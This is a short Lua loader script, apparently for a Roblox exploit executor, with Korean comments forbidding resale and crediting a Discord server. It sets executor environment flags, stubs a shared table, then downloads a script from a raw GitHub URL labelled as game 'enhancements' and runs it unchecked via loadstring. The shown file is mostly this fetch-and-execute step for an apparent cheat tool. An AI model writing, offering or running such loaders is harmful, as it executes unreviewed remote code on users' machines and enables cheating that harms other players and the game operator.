-- 스크립트를 판매 하는 행위를 금지 합니다.
-- 원본 소스 제작자 : 파 디스코드: https://discord.gg/2JEc4F42XD

getgenv().SILENT = false
getfenv(0).SILENT = false
getfenv(1).SILENT = false

local shared = getrenv().shared
if shared and rawget(shared, "r") == nil then
    rawset(shared, "r", setmetatable({}, {
        __index = function() end,
    }))
end

local payloadUrl = "https://raw.githubusercontent.com/yesmje/Public/42b2801/Unnamed%20Enhancements%20-%20honeybee%20%28PC%20fix%29.txt"

local source = game:HttpGet(payloadUrl)
local chunk, loadError = loadstring(source)

assert(chunk, loadError)
getfenv(chunk).SILENT = false
chunk()
